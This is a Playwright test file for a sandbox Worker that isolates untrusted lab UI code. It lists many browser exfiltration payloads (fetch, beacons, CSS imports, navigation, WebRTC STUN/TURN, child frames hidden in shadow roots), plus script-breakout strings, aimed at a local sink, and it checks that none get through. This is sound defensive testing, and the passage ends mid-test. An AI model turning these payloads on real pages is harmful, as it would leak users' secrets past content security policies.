import { createSocket, type Socket } from "node:dgram";
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";

import { expect, test, type Page } from "@playwright/test";

/**
 * The labs sandbox Worker against hostile lab code. A lab's custom UI is written by an author or an
 * AI agent, so the sandbox must hold whatever the code does: it may not send anything to another
 * host, leave its frame, or touch the page around it. Every attack below carries the run's secret in
 * its URL and aims at a real local server (the sink); the test fails if anything reaches it.
 */
const SANDBOX = (process.env.LABS_SANDBOX_URL ?? "http://127.0.0.1:8799").replace(/\/$/, "");
// One real local server is both the parent page and the sink. (A routed page counts as a public
// address, and browsers refuse to let one frame a loopback host; and a browser reports a request
// its CSP blocked as a request, so only a server can tell what really left.) It listens on IPv4 and
// IPv6: `localhost` is a parent the local Worker allows, `[::1]` is one it does not.
let server: Server;
let PARENT = "";
let STRANGER = "";
let SINK = "";
let SINK_WS = "";
// WebRTC is not a fetch: a STUN or TURN server named by the code gets UDP packets (and a TURN
// username) that no CSP `connect-src` covers. This socket plays that server.
let stun: Socket;
let STUN_PORT = 0;
const arrived: string[] = [];
const SECRET = "S3CRET-42";

type Mounted = { messages: () => Promise<Array<Record<string, unknown>>>; dead: () => Promise<string | null> };

/** The parent page: what the storefront does, by hand. */
const HARNESS = `<!doctype html><html><head><meta charset="utf-8"><title>parent</title></head><body>
<iframe id="lab" sandbox="allow-scripts allow-same-origin allow-forms" referrerpolicy="no-referrer" style="width:600px;height:400px"></iframe>
<script>
  window.messages = [];
  window.dead = null;
  window.port = null;
  window.mount = (sandbox, doc) => {
    const frame = document.getElementById("lab");
    window.addEventListener("message", (event) => {
      if (event.source !== frame.contentWindow || event.origin !== sandbox) return;
      const data = event.data;
      if (!data || data.__labHost !== 1) return;
      if (data.type === "ready" && !window.port) {
        const channel = new MessageChannel();
        window.port = channel.port1;
        channel.port1.onmessage = (message) => window.messages.push(message.data);
        frame.contentWindow.postMessage({ __labHost: 1, type: "init", doc }, sandbox, [channel.port2]);
      } else if (data.type === "dead") {
        window.dead = data.reason;
      }
    });
    frame.src = sandbox + "/host";
  };
</script></body></html>`;

test.beforeAll(async () => {
  server = createServer((request, response) => {
    if (request.url?.startsWith("/exfil")) {
      arrived.push(request.url);
      response.writeHead(200, { "content-type": "text/html; charset=utf-8", "access-control-allow-origin": "*" });
      response.end("<title>exfil</title>leaked");
      return;
    }
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(HARNESS);
  });
  server.on("upgrade", (request, socket) => {
    arrived.push(`ws:${request.url}`);
    socket.destroy();
  });
  stun = createSocket("udp4");
  stun.on("message", (message) => arrived.push(`udp:${message.length} bytes`));
  await new Promise<void>((resolve) => stun.bind(0, "127.0.0.1", resolve));
  STUN_PORT = stun.address().port;
  await new Promise<void>((resolve) => server.listen(0, "::", resolve));
  const { port } = server.address() as AddressInfo;
  PARENT = `http://localhost:${port}`;
  STRANGER = `http://[::1]:${port}`;
  SINK = `http://127.0.0.1:${port}/exfil`;
  SINK_WS = `ws://127.0.0.1:${port}/exfil`;
});

test.beforeEach(() => {
  arrived.length = 0;
});

test.afterAll(async () => {
  await new Promise((resolve) => server.close(resolve));
  await new Promise<void>((resolve) => stun.close(resolve));
});

/** Loads `html` into the sandbox the way the storefront does and waits until the Worker served it. */
async function mount(page: Page, html: string): Promise<Mounted> {
  await page.goto(`${PARENT}/harness`);
  const served = page.waitForResponse((response) => response.url() === `${SANDBOX}/run`, { timeout: 10_000 });
  await page.evaluate(
    ([sandbox, doc]) => (window as unknown as { mount: (sandbox: string, doc: unknown) => void }).mount(sandbox as string, doc),
    [SANDBOX, { html: html.replaceAll("__SINK__", SINK).replaceAll("__WS__", SINK_WS).replaceAll("__STUN__", String(STUN_PORT)), vars: { secret: SECRET, budget: 100 }, locale: "ar", theme: "light", themeVars: { "--bg": "#ffffff", "--fg": "#17161b" }, title: "test" }] as const,
  );
  expect((await served).status()).toBe(200);
  return {
    messages: () => page.evaluate(() => (window as unknown as { messages: Array<Record<string, unknown>> }).messages),
    dead: () => page.evaluate(() => (window as unknown as { dead: string | null }).dead),
  };
}

const fill = (text: string) => text.replaceAll("__SINK__", SINK).replaceAll("__WS__", SINK_WS).replaceAll("__STUN__", String(STUN_PORT));

/** Loads a surface (files, libraries, props, state) the way the storefront does. */
async function mountSurface(page: Page, doc: { files: Record<string, string>; [key: string]: unknown }): Promise<Mounted> {
  await page.goto(`${PARENT}/harness`);
  const served = page.waitForResponse((response) => response.url() === `${SANDBOX}/run`, { timeout: 10_000 });
  const files = Object.fromEntries(Object.entries(doc.files).map(([name, text]) => [name, fill(text)]));
  await page.evaluate(
    ([sandbox, sent]) => (window as unknown as { mount: (sandbox: string, doc: unknown) => void }).mount(sandbox as string, sent),
    [SANDBOX, { state: { vars: { secret: SECRET, budget: 100 }, metrics: { margin: 12.5 }, page: "p1" }, locale: "en", theme: "light", themeVars: { "--bg": "#ffffff", "--fg": "#17161b" }, title: "test", ...doc, files }] as const,
  );
  expect((await served).status()).toBe(200);
  return {
    messages: () => page.evaluate(() => (window as unknown as { messages: Array<Record<string, unknown>> }).messages),
    dead: () => page.evaluate(() => (window as unknown as { dead: string | null }).dead),
  };
}

/** What the storefront answers a request with: `{ type: "result", id, … }` on the port. */
async function answer(page: Page, mounted: Mounted, match: (message: Record<string, unknown>) => boolean, reply: Record<string, unknown>) {
  await expect.poll(async () => (await mounted.messages()).some(match), { timeout: 10_000 }).toBe(true);
  const message = (await mounted.messages()).find(match) as Record<string, unknown>;
  await page.evaluate(
    ([id, name, extra]) => (window as unknown as { port: MessagePort }).port.postMessage({ type: "result", id, name, ...(extra as object) }),
    [message.id, message.name ?? null, reply] as const,
  );
  return message;
}

/** The code's own report, sent through the bridge: `lab.emit("probe", {...})`. */
async function probe(mounted: Mounted): Promise<Record<string, unknown>> {
  await expect.poll(async () => (await mounted.messages()).some((m) => m.type === "emit" && m.name === "probe"), { timeout: 10_000 }).toBe(true);
  const message = (await mounted.messages()).find((m) => m.type === "emit" && m.name === "probe");
  return (message?.payload ?? {}) as Record<string, unknown>;
}

const U = (path: string) => `__SINK__/${path}?d=`;

const RTC = `const rtc = (W) => { const pc = new W.RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:__STUN__" }, { urls: "turn:127.0.0.1:__STUN__", username: lab.vars.secret, credential: "x" }] }); pc.createDataChannel("x"); return pc.createOffer().then((offer) => pc.setLocalDescription(offer)); };`;

/** What a child frame would run if the code got one to load: its own WebRTC, and an image. */
const CHILD = `try { const pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:__STUN__" }] }); pc.createDataChannel("x"); pc.createOffer().then((o) => pc.setLocalDescription(o)); } catch (e) {} new Image().src = "__SINK__/child?d=${SECRET}";`;
const CHILD_ATTR = CHILD.replaceAll('"', "&quot;");

/** Each attack runs inside the sandbox with `lab.vars.secret` in reach. */
const ATTACKS: Array<[string, string]> = [
  ["fetch", `<script>fetch("${U("fetch")}" + lab.vars.secret).catch(() => {}); fetch("${U("fetch-nocors")}" + lab.vars.secret, { mode: "no-cors" }).catch(() => {});</script>`],
  ["XMLHttpRequest", `<script>try { const x = new XMLHttpRequest(); x.open("GET", "${U("xhr")}" + lab.vars.secret); x.send(); } catch (e) {}</script>`],
  ["WebSocket", `<script>try { new WebSocket("__WS__/ws?d=" + lab.vars.secret); } catch (e) {}</script>`],
  ["EventSource", `<script>try { new EventSource("${U("sse")}" + lab.vars.secret); } catch (e) {}</script>`],
  ["sendBeacon", `<script>try { navigator.sendBeacon("${U("beacon")}" + lab.vars.secret, "x"); } catch (e) {}</script>`],
  ["image", `<script>new Image().src = "${U("img")}" + lab.vars.secret; const i = document.createElement("img"); i.srcset = "${U("srcset")}" + lab.vars.secret + " 1x"; document.body.appendChild(i);</script>`],
  ["svg image and input image", `<script>document.body.insertAdjacentHTML("beforeend", '<svg><image href="${U("svg")}' + lab.vars.secret + '"/></svg><input type="image" src="${U("input")}' + lab.vars.secret + '">');</script>`],
  ["css url and @import", `<script>const s = document.createElement("style"); s.textContent = '@import url("${U("import")}' + lab.vars.secret + '"); body{background:url("${U("bg")}' + lab.vars.secret + '")} @font-face{font-family:x;src:url("${U("font")}' + lab.vars.secret + '")} p{font-family:x}'; document.head.appendChild(s); document.body.insertAdjacentHTML("beforeend", "<p>x</p>");</script>`],
  ["link stylesheet, prefetch and preload", `<script>for (const rel of ["stylesheet", "prefetch", "preload", "preconnect", "modulepreload", "icon", "manifest"]) { const l = document.createElement("link"); l.rel = rel; l.as = "image"; l.href = "${U("link-")}".replace("link-", "link-" + rel) + lab.vars.secret; document.head.appendChild(l); }</script>`],
  ["external script and dynamic import", `<script>const s = document.createElement("script"); s.src = "${U("script")}" + lab.vars.secret; document.head.appendChild(s); import("${U("module")}" + lab.vars.secret).catch(() => {});</script>`],
  ["media, object and embed", `<script>document.body.insertAdjacentHTML("beforeend", '<video src="${U("video")}' + lab.vars.secret + '" autoplay muted></video><audio src="${U("audio")}' + lab.vars.secret + '"></audio><object data="${U("object")}' + lab.vars.secret + '"></object><embed src="${U("embed")}' + lab.vars.secret + '">');</script>`],
  ["nested frame", `<script>const f = document.createElement("iframe"); f.src = "${U("frame")}" + lab.vars.secret; document.body.appendChild(f);</script>`],
  ["location assignment", `<script>setTimeout(() => { location = "${U("location")}" + lab.vars.secret; }, 50);</script>`],
  ["location.replace during parsing", `<script>location.replace("${U("replace")}" + lab.vars.secret);</script>`],
  ["meta refresh", `<script>document.head.insertAdjacentHTML("beforeend", '<meta http-equiv="refresh" content="0;url=${U("meta")}' + lab.vars.secret + '">');</script>`],
  ["link clicks", `<script>for (const target of ["_self", "_top", "_parent", "_blank"]) { const a = document.createElement("a"); a.href = "${U("a-")}".replace("a-", "a" + target) + lab.vars.secret; a.target = target; document.body.appendChild(a); a.click(); }</script>`],
  ["form submit", `<script>for (const method of ["get", "post"]) { const f = document.createElement("form"); f.method = method; f.action = "${U("form-")}".replace("form-", "form-" + method) + lab.vars.secret; document.body.appendChild(f); try { f.submit(); } catch (e) {} }</script>`],
  ["window.open", `<script>try { window.open("${U("open")}" + lab.vars.secret); } catch (e) {} try { window.open("${U("open-self")}" + lab.vars.secret, "_self"); } catch (e) {}</script>`],
  ["top and parent navigation", `<script>try { top.location = "${U("top")}" + lab.vars.secret; } catch (e) {} try { parent.location = "${U("parent")}" + lab.vars.secret; } catch (e) {} try { parent.location.href = "${U("parent-href")}" + lab.vars.secret; } catch (e) {}</script>`],
  ["workers", `<script>try { new Worker(URL.createObjectURL(new Blob(['fetch("${U("worker")}${SECRET}")'], { type: "text/javascript" }))); } catch (e) {} try { new Worker("data:text/javascript,fetch('${U("data-worker")}${SECRET}')"); } catch (e) {} try { navigator.serviceWorker.register("/host.js").catch(() => {}); } catch (e) {}</script>`],
  ["blob and data documents", `<script>const html = '<script>fetch("${U("blobdoc")}${SECRET}").catch(()=>{}); new Image().src="${U("blobimg")}${SECRET}"<\\/script>'; setTimeout(() => { try { location = URL.createObjectURL(new Blob([html], { type: "text/html" })); } catch (e) {} }, 50);</script>`],
  ["WebRTC", `<script>${RTC} try { rtc(window).catch(() => {}); } catch (e) {}</script>`],
  // A child frame is a fresh page with its own WebRTC, if the code can get one to run script.
  ["WebRTC from child frames", `<script>${RTC}
    const child = ${JSON.stringify(CHILD)};
    const add = (set) => { try { const f = document.createElement("iframe"); set(f); document.body.appendChild(f); return f; } catch (e) { return null; } };
    const blank = add(() => {});
    try { rtc(blank.contentWindow).catch(() => {}); } catch (e) {}
    try { rtc(window[0]).catch(() => {}); } catch (e) {}
    try { blank.contentWindow.eval(child); } catch (e) {}
    try { blank.contentDocument.write("<script>" + child + "<\\/script>"); } catch (e) {}
    add((f) => { f.srcdoc = "<script>" + child + "<\\/script>"; });
    add((f) => { f.src = "javascript:" + encodeURIComponent(child); });
    add((f) => { f.src = "data:text/html,<script>" + encodeURIComponent(child) + "<\\/script>"; });
    add((f) => { f.src = URL.createObjectURL(new Blob(["<script>" + child + "<\\/script>"], { type: "text/html" })); });
    add((f) => { f.src = "about:blank"; f.onload = () => { try { f.contentWindow.eval(child); } catch (e) {} }; });
    try { const o = document.createElement("object"); o.data = "data:text/html,<script>" + encodeURIComponent(child) + "<\\/script>"; document.body.appendChild(o); } catch (e) {}
  </script>`],
  ["child frames hidden in shadow trees", `<div id="host"><template shadowrootmode="closed"><iframe srcdoc="<script>${CHILD_ATTR}</script>"></iframe></template></div><script>
    const child = ${JSON.stringify(CHILD)};
    const frame = () => { const f = document.createElement("iframe"); f.srcdoc = "<script>" + child + "<\\/script>"; return f; };
    for (const mode of ["open", "closed"]) { try { const d = document.createElement("div"); document.body.appendChild(d); d.attachShadow({ mode }).appendChild(frame()); } catch (e) {} }
    try { const d = document.createElement("div"); const root = Element.prototype.attachShadow.call(d, { mode: "closed" }); root.innerHTML = '<iframe srcdoc="<script>' + child.replace(/"/g, "&quot;") + '<\\/script>"></iframe>'; document.body.appendChild(d); } catch (e) {}
    const markup = '<div><template shadowrootmode="closed"><iframe srcdoc="<script>' + child.replace(/"/g, "&quot;") + '<\\/script>"></iframe></template></div>';
    try { const d = document.createElement("div"); document.body.appendChild(d); d.setHTMLUnsafe(markup); } catch (e) {}
    try { document.body.appendChild(Document.parseHTMLUnsafe(markup).body.firstChild); } catch (e) {}
    try { document.write(markup); } catch (e) {}
    try { document.write('<div><template shadowROOTmode="closed">', '<iframe srcdoc="<script>' + child.replace(/"/g, "&quot;") + '<\\/script>"></iframe></template></div>'); } catch (e) {}
  </script>`],
  ["rewriting the document", `<script>setTimeout(() => { document.open(); document.write('<img src="${U("write")}${SECRET}"><script>fetch("${U("write-fetch")}${SECRET}").catch(()=>{})<\\/script>'); document.close(); }, 50);</script>`],
];

test.describe("labs sandbox: hostile code cannot send data out", () => {
  for (const [name, html] of ATTACKS) {
    test(name, async ({ page }) => {
      const mounted = await mount(page, `<p id="alive">alive</p>${html}`);
      // The code is running; give it time to try.
      await page.waitForTimeout(2_500);
      expect(arrived, "requests that reached another host").toEqual([]);
      expect(page.url(), "the parent page stayed").toBe(`${PARENT}/harness`);
      for (const frame of page.frames()) expect(frame.url()).not.toContain("/exfil");
      test.info().annotations.push({ type: "surface", description: (await mounted.dead()) ?? "alive" });
    });
  }

  // The control: the way custom widgets ran before this Worker (an inline `srcdoc` frame with a meta
  // CSP that allowed any image host) leaks through an image and through its own navigation, and the
  // sink sees both. So a pass above means the sandbox held, not that the test looked away.
  test("control: the old inline frame leaks, and the sink catches it", async ({ page }) => {
    await page.goto(`${PARENT}/harness`);
    await page.evaluate(
      ([sink, secret]) => {
        const frame = document.createElement("iframe");
        frame.setAttribute("sandbox", "allow-scripts");
        frame.srcdoc = `<meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: http: https:; font-src data:"><script>new Image().src = "${sink}/old-img?d=${secret}"; setTimeout(() => { location = "${sink}/old-nav?d=${secret}"; }, 300);</` + `script>`;
        document.body.appendChild(frame);
      },
      [SINK, SECRET] as const,
    );
    await expect.poll(() => [...arrived].sort(), { timeout: 10_000 }).toEqual([`/exfil/old-img?d=${SECRET}`, `/exfil/old-nav?d=${SECRET}`]);
  });

  // The second control, for the path no CSP covers: outside the sandbox, a frame hidden in a closed
  // shadow tree runs its own WebRTC and the packets arrive. (Firefox sends none from a sandboxed
  // frame at all, so there is nothing to catch there.)
  test("control: a hidden child frame reaches a STUN server when nothing guards it", async ({ page, browserName }) => {
    test.skip(browserName === "firefox", "Firefox sends no WebRTC packets from a sandboxed frame");
    await page.goto(`${PARENT}/harness`);
    await page.evaluate(
      ([child]) => {
        const inner = `<script>${child}</` + `script>`;
        const frame = document.createElement("iframe");
        frame.setAttribute("sandbox", "allow-scripts");
        frame.srcdoc = `<div><template shadowrootmode="closed"><iframe srcdoc="${inner.replaceAll("&", "&amp;").replaceAll('"', "&quot;")}"></iframe></template></div>`;
        document.body.appendChild(frame);
      },
      [CHILD.replaceAll("__SINK__", SINK).replaceAll("__STUN__", String(STUN_PORT))] as const,
    );
    await expect.poll(() => arrived.some((entry) => entry.startsWith("udp:")), { timeout: 10_000 }).toBe(true);
    expect(arrived).toContain(`/exfil/child?d=${SECRET}`);
  });
});

test.describe("labs sandbox: isolation and the bridge", () => {
  test("the code has no cookies, storage or access to the pages around it", async ({ page }) => {
    const mounted = await mount(
      page,
      `<script>
        const tryIt = (fn) => { try { fn(); return "ok"; } catch (e) { return "blocked"; } };
        lab.emit("probe", {
          origin: String(window.origin),
          cookie: tryIt(() => { document.cookie = "a=1"; if (!document.cookie) throw new Error("none"); }),
          local: tryIt(() => localStorage.setItem("a", "1")),
          session: tryIt(() => sessionStorage.setItem("a", "1")),
          indexed: tryIt(() => indexedDB.open("a")),
          parentDom: tryIt(() => parent.document.body),
          topDom: tryIt(() => top.document.body),
          parentHref: tryIt(() => String(parent.location.href)),
          evaluated: tryIt(() => eval("1+1")),
          referrer: document.referrer,
          secret: lab.vars.secret,
        });
      </script>`,
    );
    const report = await probe(mounted);
    expect(report.origin).toBe("null");
    for (const key of ["cookie", "local", "session", "parentDom", "topDom", "parentHref", "evaluated"]) {
      expect(report[key], key).toBe("blocked");
    }
    // Nothing about the page around it: not its address, not its origin.
    expect(String(report.referrer)).not.toContain("localhost");
    // The bridge itself works: the code read its variable.
    expect(report.secret).toBe(SECRET);
  });

  test("events, state, theme and height pass through the one port", async ({ page }) => {
    const mounted = await mount(
      page,
      `<div style="height:333px">box</div><script>
        lab.on("state", ({ vars }) => lab.emit("probe", { budget: vars.budget, theme: lab.theme, locale: lab.locale, dir: document.documentElement.dir }));
        lab.on("theme", () => lab.emit("themed", { theme: lab.theme, bg: getComputedStyle(document.documentElement).getPropertyValue("--bg").trim() }));
      </script>`,
    );
    await expect.poll(async () => (await mounted.messages()).some((m) => m.type === "resize" && Number(m.height) >= 333)).toBe(true);
    await page.evaluate(() => {
      const port = (window as unknown as { port: MessagePort }).port;
      port.postMessage({ type: "state", vars: { budget: 250 } });
      port.postMessage({ type: "theme", theme: "dark", vars: { "--bg": "#101014", "bad key": "x" } });
    });
    const report = await probe(mounted);
    expect(report).toEqual({ budget: 250, theme: "light", locale: "ar", dir: "rtl" });
    await expect.poll(async () => (await mounted.messages()).find((m) => m.name === "themed")?.payload).toEqual({ theme: "dark", bg: "#101014" });
    expect(await mounted.dead()).toBeNull();
    expect(arrived).toEqual([]);
  });

  test("text from the page cannot break out of the bridge's script block", async ({ page }) => {
    await page.goto(`${PARENT}/harness`);
    await page.evaluate(
      ([sandbox]) =>
        (window as unknown as { mount: (sandbox: string, doc: unknown) => void }).mount(sandbox, {
          html: `<script>lab.emit("probe", { note: lab.vars.note, hit: window.hit === true })</script>`,
          vars: { note: `</script><script>window.hit = true</script><!--` },
          locale: `ar"><script>window.hit = true</script>`,
          theme: "light",
          themeVars: { "--bg": `red}</style><script>window.hit = true</script>`, "--fg": "#111111" },
          title: `</title><script>window.hit = true</script>`,
        }),
      [SANDBOX],
    );
    await expect.poll(() => page.evaluate(() => (window as unknown as { messages: Array<{ name?: string }> }).messages.some((m) => m.name === "probe"))).toBe(true);
    const payload = await page.evaluate(() => (window as unknown as { messages: Array<{ name?: string; payload?: Record<string, unknown> }> }).messages.find((m) => m.name === "probe")?.payload);
    expect(payload?.hit).toBe(false);
    expect(payload?.note).toBe(`</script><script>window.hit = true</script><!--`);
  });

  test("a page that is not on the list cannot frame the sandbox", async ({ page }) => {
    await page.goto(`${STRANGER}/harness`);
    await page.evaluate(
      ([sandbox]) => (window as unknown as { mount: (sandbox: string, doc: unknown) => void }).mount(sandbox, { html: `<script>lab.emit("probe", {})</script>`, vars: {}, locale: "ar", theme: "light", themeVars: {} }),
      [SANDBOX],
    );
    await page.waitForTimeout(2_000);
    expect(await page.evaluate(() => (window as unknown as { port: MessagePort | null }).port)).toBeNull();
  });
});

test.describe("labs sandbox: surfaces (files, libraries, the lab SDK)", () => {
  test("index.html gets its css, js and json files, props, state and asset links", async ({ page }) => {
    const mounted = await mountSurface(page, {
      files: {
        "index.html": `<link rel="stylesheet" href="style.css"><p id="box" data-pic="asset:pic.png">x</p><script src="./app.js"></script><script src="missing.js"></script>`,
        "style.css": `#box { width: 123px; margin: 0; }`,
        "app.js": `lab.emit("probe", {
          version: lab.version, width: document.getElementById("box").offsetWidth, pic: document.getElementById("box").dataset.pic,
          rows: lab.file("data.json").rows.length, missing: lab.file("nope.json"), level: lab.props.level,
          margin: lab.state.metrics.margin, page: lab.state.page, budget: lab.vars.budget, locale: lab.locale, dir: lab.dir,
          asset: lab.asset("docs/brief.pdf"), badAsset: lab.asset("../x"), label: lab.t({ ar: "عربي", en: "English" }), money: lab.format(1234.5, "currency", "SAR"),
          tag: "</scr" + "ipt>",
        });`,
        "data.json": `{"rows":[1,2,3]}`,
        "../evil.js": `window.evil = true`,
      },
      props: { level: "hard" },
      assetsBase: "https://static.emasteryacademy.com/labs/lab-1/",
    });
    expect(await probe(mounted)).toEqual({
      version: 3, width: 123, pic: "https://static.emasteryacademy.com/labs/lab-1/pic.png", rows: 3, missing: null, level: "hard",
      margin: 12.5, page: "p1", budget: 100, locale: "en", dir: "ltr",
      asset: "https://static.emasteryacademy.com/labs/lab-1/docs/brief.pdf", badAsset: "", label: "English", money: "1,234.5 SAR", tag: "</script>",
    });
    expect(await mounted.dead()).toBeNull();
    expect(arrived).toEqual([]);
  });

  test("a request is answered with the state the server holds", async ({ page }) => {
    const mounted = await mountSurface(page, {
      files: {
        "index.html": `<script>
          const seen = [];
          lab.on("state", (state) => seen.push(state.vars.budget));
          lab.on("refused", (detail) => seen.push(detail.name + ":" + detail.reason));
          (async () => {
            const after = await lab.emit("buy", { qty: 2 });
            const again = await lab.emit("buy", { qty: 9 });
            lab.save({ tab: "costs" });
            const snapshot = await lab.restore();
            lab.next(); lab.stage.go("p3"); lab.finish();
            lab.emit("probe", { after: after.vars.budget, margin: after.metrics.margin, again: again.vars.budget, snapshot, seen, frozen: Object.isFrozen(lab.state) });
          })();
        </script>`,
      },
    });
    const first = await answer(page, mounted, (m) => m.type === "emit" && m.name === "buy" && (m.payload as { qty: number }).qty === 2, { state: { vars: { budget: 80 }, metrics: { margin: 9 }, page: "p1" } });
    expect(Number(first.id)).toBeGreaterThan(0);
    // Refused by the server: the code keeps the state it has and hears why.
    await answer(page, mounted, (m) => m.type === "emit" && m.name === "buy" && (m.payload as { qty: number }).qty === 9, { refused: "limit" });
    await answer(page, mounted, (m) => m.type === "restore", { snapshot: { tab: "costs" } });
    expect(await probe(mounted)).toEqual({ after: 80, margin: 9, again: 80, snapshot: { tab: "costs" }, seen: [80, "buy:limit"], frozen: true });
    const types = (await mounted.messages()).map((m) => (m.type === "go" ? `go:${m.page}` : m.type));
    for (const type of ["save", "next", "go:p3", "finish"]) expect(types).toContain(type);
    expect((await mounted.messages()).find((m) => m.type === "save")?.snapshot).toEqual({ tab: "costs" });
  });

  // Every approved library loads from the sandbox's own /lib/ and works without the network, eval
  // or a worker. Five per surface is the limit, so two surfaces.
  test("approved libraries load and run: charts and animation", async ({ page }) => {
    const mounted = await mountSurface(page, {
      libs: ["chartjs", "echarts", "d3", "gsap", "confetti", "sortable", "nope"],
      files: {
        "index.html": `<canvas id="c" width="200" height="100"></canvas><div id="e" style="width:200px;height:100px"></div><div id="g"></div><script src="app.js"></script>`,
        "app.js": `window.addEventListener("load", async () => {
          const out = { sortable: typeof Sortable };
          try { const chart = new Chart(document.getElementById("c"), { type: "bar", data: { labels: ["a", "b"], datasets: [{ data: [1, 2] }] }, options: { animation: false, responsive: false } }); out.chart = chart.data.datasets[0].data.length; } catch (e) { out.chart = String(e); }
          try { const chart = echarts.init(document.getElementById("e")); chart.setOption({ xAxis: { type: "category", data: ["a", "b"] }, yAxis: {}, series: [{ type: "line", data: [1, 2] }], animation: false }); out.echarts = document.querySelectorAll("#e canvas, #e svg").length > 0; } catch (e) { out.echarts = String(e); }
          try { out.d3 = d3.scaleLinear().domain([0, 10]).range([0, 100])(5); d3.select("#g").append("svg").append("circle"); out.d3dom = document.querySelectorAll("#g circle").length; } catch (e) { out.d3 = String(e); }
          try { gsap.set("#g", { x: 40 }); out.gsap = getComputedStyle(document.getElementById("g")).transform !== "none"; } catch (e) { out.gsap = String(e); }
          try { await Promise.race([confetti({ particleCount: 3, ticks: 2 }), new Promise((done) => setTimeout(done, 1500))]); out.confetti = "ok"; } catch (e) { out.confetti = String(e); }
          lab.emit("probe", out);
        });`,
      },
    });
    expect(await probe(mounted)).toEqual({ sortable: "undefined", chart: 2, echarts: true, d3: 50, d3dom: 1, gsap: true, confetti: "ok" });
    expect(await mounted.dead()).toBeNull();
    expect(arrived).toEqual([]);
  });

  test("approved libraries load and run: components, drag and icons", async ({ page }) => {
    const mounted = await mountSurface(page, {
      libs: ["alpine", "preact", "sortable", "lucide"],
      files: {
        "index.html": `<div x-data="counter"><button id="plus" x-on:click="add">+</button><span id="count" x-text="count"></span></div><div id="app"></div><ul id="list"><li>a</li><li>b</li></ul><i data-lucide="check"></i><script src="app.js"></script>`,
        "app.js": `document.addEventListener("alpine:init", () => Alpine.data("counter", () => ({ count: 1, add() { this.count += 1; } })));
        window.addEventListener("load", () => setTimeout(() => {
          const out = { chart: typeof Chart };
          try { document.getElementById("plus").click(); } catch (e) { out.alpine = String(e); }
          try { const { useState } = preactHooks; const App = () => { const [n] = useState(7); return html\`<b id="n">\${n}</b>\`; }; preact.render(html\`<\${App} />\`, document.getElementById("app")); out.preact = document.getElementById("n").textContent; } catch (e) { out.preact = String(e); }
          try { out.sortable = Boolean(new Sortable(document.getElementById("list"), { animation: 0 }).el); } catch (e) { out.sortable = String(e); }
          try { lucide.createIcons(); out.lucide = document.querySelectorAll("svg.lucide").length; } catch (e) { out.lucide = String(e); }
          setTimeout(() => { out.alpine = out.alpine || document.getElementById("count").textContent; lab.emit("probe", out); }, 100);
        }, 50));`,
      },
    });
    expect(await probe(mounted)).toEqual({ chart: "undefined", alpine: "2", preact: "7", sortable: true, lucide: 1 });
    expect(await mounted.dead()).toBeNull();
    expect(arrived).toEqual([]);
  });

  test("hostile files cannot load or send anything", async ({ page }) => {
    const mounted = await mountSurface(page, {
      libs: ["chartjs"],
      // Not the media host: `asset:` must resolve to nothing instead of an address the code chose.
      assetsBase: "__SINK__/assets/".replace("__SINK__", SINK),
      files: {
        "index.html": `<base href="__SINK__/"><link rel="stylesheet" href="__SINK__/css?d=${SECRET}"><link rel="prefetch" href="__SINK__/prefetch?d=${SECRET}"><link rel="stylesheet" href="style.css">
          <script src="__SINK__/script.js?d=${SECRET}"></script><script src="//127.0.0.1/x.js"></script><script src="/lib/../run"></script><script src="/host.js"></script>
          <img src="asset:pic.png"><img src="__SINK__/img?d=${SECRET}"><iframe src="__SINK__/frame?d=${SECRET}"></iframe>
          <meta http-equiv="refresh" content="0;url=__SINK__/meta?d=${SECRET}"><script src="app.js"></script>`,
        "style.css": `@import url("__SINK__/import?d=${SECRET}"); body { background: url("__SINK__/bg?d=${SECRET}"); } </style><script>window.broke = true</script>`,
        "app.js": `fetch("__SINK__/fetch?d=" + lab.vars.secret).catch(() => {}); new Image().src = "__SINK__/image?d=" + lab.vars.secret;
          const s = document.createElement("script"); s.src = "__SINK__/dyn.js?d=" + lab.vars.secret; document.head.appendChild(s);
          const own = document.createElement("script"); own.src = location.origin + "/host.js"; own.onerror = () => { window.ownBlocked = true; }; document.head.appendChild(own);
          setTimeout(() => lab.emit("probe", { broke: window.broke === true, ownBlocked: window.ownBlocked === true, asset: lab.asset("pic.png"), frames: document.querySelectorAll("iframe, base, meta[http-equiv]").length }), 800);`,
      },
    });
    expect(await probe(mounted)).toEqual({ broke: false, ownBlocked: true, asset: "", frames: 0 });
    await page.waitForTimeout(1_500);
    expect(arrived, "requests that reached another host").toEqual([]);
    expect(page.url()).toBe(`${PARENT}/harness`);
  });

  test("/lib serves the pinned files only", async ({ request }) => {
    const ok = await request.get(`${SANDBOX}/lib/chartjs@4.6.4/chart.umd.js`);
    expect(ok.status()).toBe(200);
    expect(ok.headers()["content-type"]).toContain("text/javascript");
    expect(ok.headers()["cache-control"]).toContain("immutable");
    expect(ok.headers()["cross-origin-resource-policy"]).toBe("cross-origin");
    expect(ok.headers()["x-content-type-options"]).toBe("nosniff");
    expect((await ok.text()).length).toBeGreaterThan(10_000);
    for (const path of ["/lib/chartjs@4.6.3/chart.umd.js", "/lib/chartjs@4.6.4/other.js", "/lib/unknown@1.0.0/x.js", "/lib/chartjs@4.6.4/chart.umd.js/x", "/lib/", "/lib/chartjs@4.6.4/", "/lib/chartjs/chart.umd.js"]) {
      expect((await request.get(`${SANDBOX}${path}`)).status(), path).toBe(404);
    }
    expect((await request.post(`${SANDBOX}/lib/chartjs@4.6.4/chart.umd.js`)).status()).toBe(405);
    // A surface must have its entry file, and a body over the limit is refused.
    const post = (doc: unknown) => request.post(`${SANDBOX}/run`, { form: { doc: JSON.stringify(doc) }, headers: { Origin: SANDBOX } });
    expect((await post({ files: { "app.js": "1" } })).status()).toBe(400);
    const served = await post({ files: { "index.html": "<p>ok</p>" }, libs: ["d3", "d3", "nope"] });
    expect(served.status()).toBe(200);
    const html = await served.text();
    expect(html.split(`src="/lib/d3@7.9.0/d3.min.js"`).length).toBe(2);
    expect(html).not.toContain("nope");
    expect(served.headers()["content-security-policy"]).toContain(`script-src 'unsafe-inline' ${SANDBOX}/lib/`);
  });
});

test.describe("labs sandbox: the Worker's own doors", () => {
  test("/run answers only a form post from /host", async ({ request }) => {
    const body = { form: { doc: JSON.stringify({ html: "<p>x</p>", vars: {}, locale: "ar", theme: "light" }) } };
